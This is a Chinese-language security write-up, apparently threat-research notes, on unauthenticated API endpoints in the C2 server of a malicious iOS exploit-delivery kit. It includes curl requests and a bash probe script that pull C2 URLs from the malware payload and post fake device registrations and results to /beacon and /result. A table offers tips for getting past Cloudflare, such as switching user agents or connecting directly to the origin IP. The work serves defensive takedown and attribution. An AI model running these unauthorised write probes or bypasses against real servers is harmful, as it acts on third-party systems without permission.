# 攻击基础设施 C2 接口未授权访问（darksword 投递套件）

## 0. 适用面与指纹

目标是一类「攻击载荷投递 + C2 回传」套件，形态通常是：

- 静态落地页 `/gate.html?embed=1`：按 UA / iOS 版本跳转
  - iOS >= 18 → `/lj/group.html` → `rce_loader.js`（darksword 攻击链）
  - 旧版本 → `/qqtime/qqtime.html` 之类的诱饵页
- 大体积恶意 worker：`/lj/pe_worker.js`（数百 KB，含 C2 常量与采集路径，如 keychain dump 落盘路径）
- 控制面 API 与落地页同域或挂在兄弟子域，全部走 443 / TLS，前置常见 Cloudflare

**前置条件：无需任何账号、Cookie、Token、签名。** 只需能访问域名。

## 1. 未授权读取攻击链配置

```http
GET /api/chain-targets HTTP/1.1
Host: <TARGET>
User-Agent: curl/7.81.0
```

```json
HTTP 200 application/json
{
  "chain": "darksword",
  "usable_grade": "LIVE",
  "weaponized": true,
  "exfil": {
    "host": "<请求时的 Host，被反射>",
    "http_port": 443,
    "https_port": 443,
    "tls": true,
    "prefer_https": true,
    "stats_url": "https://<TARGET>/stats"
  }
}
```

判据：

- `200` + `Content-Type: application/json`
- body 是业务结构（`chain` / `usable_grade` / `weaponized` / `exfil`），不是 SPA 回落
- `exfil.host` == 你请求的 Host ⇒ Host 反射，同一后端被多个域名复用；拿这个点做**同套件兄弟子域枚举**最省事

## 2. 从载荷里提取真实 C2 端点

```bash
curl -s https://<TARGET>/lj/pe_worker.js -o pe_worker.js
wc -c pe_worker.js            # 本案例 870706 字节
grep -nE 'C2_BEACON_URL|C2_RESULT_URL|C2_[A-Z_]+' pe_worker.js
```

典型输出：

```js
const C2_BEACON_URL = "https://<C2_SUBDOMAIN>:443/beacon";
const C2_RESULT_URL = "https://<C2_SUBDOMAIN>:443/result";
```

同时可 grep 出采集面证据（keychain / 相册 / 通讯录落盘路径，如 `/tmp/keychain_c2_dump.json`），用于给这套载荷定性。

## 3. 设备注册接口无鉴权（POST /beacon）

```bash
curl -k -X POST https://<C2_HOST>/beacon \
  -H 'Content-Type: application/json' \
  -d '{"uuid":"0000000000000000","device_info":{"machine":"probe"},"status":"idle","channel_code":"probe"}'
```

```json
HTTP 200 application/json
{"ok": 1, "client_ip": "<服务端看到的出口 IP>", "params": {"interval": 45}}
```

判据：`ok=1` 且回显 `client_ip` 与服务端下发 `params`。**能注册成功并拿到下发配置 = 设备登记写面完全开放**，任意第三方可伪造设备上线，污染 C2 的设备池与后续任务分配。

## 4. 结果上报接口无鉴权（POST /result）

```bash
curl -k -X POST https://<C2_HOST>/result \
  -H 'Content-Type: application/json' \
  -d '{"uuid":"0000000000000000","cmd_id":"probe","output":"probe"}'
```

```json
HTTP 200 application/json
{"status": "ok"}
```

判据：`{"status":"ok"}`。任意人可向 C2 写入任意上报内容，破坏数据可信度（伪造回传、投毒结果集）。

## 5. 一次性探测脚本（只读 + probe 写）

```bash
BASE="${1:-https://<TARGET>}"
echo "== chain-targets"; curl -s -m 15 "$BASE/api/chain-targets"; echo
echo "== payload";       curl -s -m 30 "$BASE/lj/pe_worker.js" | grep -oE 'C2_(BEACON|RESULT)_URL = "[^"]+"' | sort -u
C2=$(curl -s -m 30 "$BASE/lj/pe_worker.js" | grep -oE 'https://[^"]+/beacon' | head -1 | sed 's#/beacon##')
[ -n "$C2" ] || C2="$BASE"
echo "== beacon @ $C2"
curl -s -k -m 15 -X POST "$C2/beacon" -H 'Content-Type: application/json' \
  -d '{"uuid":"0000000000000000","device_info":{"machine":"probe"},"status":"idle","channel_code":"probe"}'; echo
echo "== result @ $C2"
curl -s -k -m 15 -X POST "$C2/result" -H 'Content-Type: application/json' \
  -d '{"uuid":"0000000000000000","cmd_id":"probe","output":"probe"}'; echo
```

## 6. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 200 但目标是 SPA / `text/html` | 打到静态回落，路径或 vhost 不对；换兄弟子域试 |
| 某子域 404，另一子域 200 | 后端按 Host 分流，`/api/chain-targets` 只在挂了该 API 的域名上生效 |
| Cloudflare 403 / 挑战页 | 换浏览器 UA（移动端 UA 常更通），或直连源站 IP + `--resolve` |
| `/beacon` 返回 `{"ok":0}` | `channel_code` 有白名单，取投递页 JS 里出现过的 channel 值 |
| `pe_worker.js` 拉不到 | 可能按 Referer/UA 分发，先访问 `/gate.html?embed=1` 再取 |

## 7. 影响定性

C2 的配置读取面与数据通道面同时对外裸奔：

- 情报侧：暴露武器化状态（`weaponized:true`、`usable_grade:LIVE`）、攻击链代号、回传通道参数，等于自曝基础设施
- 完整性/可用性侧：任意人可注册伪造设备、写入任意上报结果，C2 数据可信度归零
- 处置侧：`/api/chain-targets` 的 Host 反射 + `stats_url` 可用来快速圈定同一套件的全部兄弟域名，做统一封禁/取证

## 8. 边界提醒

`/beacon` 与 `/result` 都是写接口。验证时：

- 只用全 0 的 uuid 与 `probe` 字样，不覆盖真实数据、不伪造真实用户设备
- 不做批量注册（会污染设备池，也可能触达运营侧告警）
- 记录请求与回显即可，无需上传真实采集内容
